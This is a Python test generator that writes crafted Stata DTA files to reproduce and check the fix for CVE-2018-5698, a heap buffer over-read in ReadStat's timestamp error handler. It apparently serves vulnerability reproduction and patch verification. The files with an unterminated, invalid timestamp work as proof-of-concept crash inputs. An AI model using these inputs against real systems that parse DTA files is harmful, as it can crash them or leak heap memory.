#!/usr/bin/env python3
"""Generate input files that probe the error-message over-read of CVE-2018-5698.

Usage: python3 rsts5698_cases.py OUTDIR

The reported failure is a heap-buffer-over-read in dta_parse_timestamp
(src/stata/readstat_dta_parse_timestamp.c): when the DTA timestamp string
does not parse, the error handler formats it with
`snprintf(..., "%*s", (int)len, (int)-len, data)`.  `%*s` treats `data` as
a NUL-terminated C string with a field width, so printf reads `data` until
it finds a NUL byte; the timestamp buffer is `malloc(timestamp_len)` and is
not NUL-terminated, so the read runs past the allocation.  The fix uses
`%.*s`, a precision, which reads at most `len` bytes.

The invariant: the error-formatting read must stop within the len-byte
buffer passed to the parser, i.e. it must not depend on a NUL terminator
that the buffer is not guaranteed to carry.

The cases are built as old (pre-117, non-xmlish) DTA files, version byte
107 (the version the dataset PoC uses: 105 <= 107 < 108, so
timestamp_len = 18, file_is_xmlish = 0).  The byte window the parser copies
into the 18-byte timestamp buffer was calibrated against the base binary
(logs/readstat.cve-2018-5698/cases_calibration.log): it is file offsets
[42, 60), after a 12-byte header and a 30-byte label region.  The parser
decrements the read length to 17 and calls dta_parse_timestamp with a
17-long view of the 18-byte buffer.  Each case varies the timestamp
content: whether it parses, and where (if anywhere) the first NUL byte
lies.  A NUL inside the buffer stops printf in bounds; no NUL in the buffer
is the over-read.

The generator writes OUTDIR/<name>.dta for every case and OUTDIR/cases.tsv
with `name<TAB>path<TAB>note`.  The dataset PoC is copied in as d_poc when
POC env var points at it.
"""
import os
import struct
import sys
from pathlib import Path

VERSION = 107          # old DTA, non-xmlish; 105 <= v < 108
LABEL_REGION = 30      # bytes between the 12-byte header and the timestamp
TS_LEN = 18            # timestamp_len for v >= 105; the parser buffer size


def header():
    # ds_format, byteorder, filetype, unused, int16 nvar, int32 nobs.
    # 12 bytes: "<BBBBhxxi" (int16 at offset 4, int32 at offset 8).
    # byteorder 0x02 (DTA_LOHI) == little-endian machine, so no bswap and
    # nvar/nobs are read as-is; nvar small so descriptor reads stay cheap.
    return struct.pack("<BBBBhxxi", VERSION, 0x02, 0x01, 0x00, 1, 0)


def dta(ts):
    """ts: 18 bytes placed at the timestamp window (file offsets 42..60)."""
    assert len(ts) == TS_LEN, len(ts)
    # label region: non-NUL filler so the label's last byte is non-NUL.
    return header() + b"L" * LABEL_REGION + ts


def ts_field(core):
    """Pad/truncate a timestamp core to the 18-byte field with 'A' filler."""
    b = core if isinstance(core, bytes) else core.encode()
    if len(b) < TS_LEN:
        b = b + b"A" * (TS_LEN - len(b))
    return b[:TS_LEN]


def main():
    outdir = Path(sys.argv[1])
    outdir.mkdir(parents=True, exist_ok=True)
    cases = []

    def add(name, ts, note):
        path = outdir / f"{name}.dta"
        path.write_bytes(dta(ts_field(ts)))
        cases.append((name, str(path), note))

    # Unterminated, invalid: no NUL anywhere in the 18-byte buffer, does not
    # parse as a timestamp -> the error path over-reads past the allocation.
    add("d_unterm_invalid", b"Z" * TS_LEN,
        "invalid, no NUL in buffer: error path over-reads")
    # Same shape, different filler, to show the over-read is not filler
    # specific.
    add("d_unterm_invalid2", b"kkkkkkkkkkkkkkkkkk",
        "invalid, no NUL (k filler like the PoC): over-reads")
    # First NUL at the last in-bounds byte (index 17): printf stops in
    # bounds, no over-read, still invalid.  timestamp_buffer[17]==0 with a
    # non-NUL last label byte triggers the memmove hack, shifting content.
    add("d_nul_end", b"Z" * 17 + b"\x00",
        "invalid, NUL at the last byte: read stops in bounds")
    # First NUL in the middle (index 8): printf stops well inside the
    # buffer, no over-read, still invalid.
    add("d_nul_mid", b"Z" * 8 + b"\x00" + b"Z" * 9,
        "invalid, NUL at index 8: read stops in bounds")
    # First NUL at index 1: parse still entered (buffer[0] != 0), stops at
    # index 1, no over-read.
    add("d_nul_early", b"Z" + b"\x00" + b"Z" * 16,
        "invalid, NUL at index 1: read stops in bounds")
    # A valid Stata timestamp: "dd Mon yyyy hh:mm" (17 chars) parses, so the
    # error path is never taken on any build.
    add("d_valid", b"13 Jan 2018 20:26A",
        "valid timestamp: error path not taken on any build")
    # A valid timestamp of a different value, to confirm valid parsing is
    # unchanged by the patch.
    add("d_valid2", b"01 Dec 1999 00:00A",
        "valid timestamp (different value): parses on any build")
    # buffer[0] == 0 (NUL first byte): the parser is skipped entirely
    # (timestamp_buffer[0] guard), so no error path and no over-read.
    add("d_first_nul", b"\x00" + b"Z" * 17,
        "first byte NUL: dta_parse_timestamp not called")

    poc = os.environ.get("POC")
    if poc and Path(poc).exists():
        dest = outdir / "d_poc.dta"
        dest.write_bytes(Path(poc).read_bytes())
        cases.insert(0, ("d_poc", str(dest),
                         "dataset PoC (unterminated invalid timestamp)"))

    with open(outdir / "cases.tsv", "w") as f:
        for name, path, note in cases:
            f.write(f"{name}\t{path}\t{note}\n")
    print(f"wrote {len(cases)} cases to {outdir}")


if __name__ == "__main__":
    main()
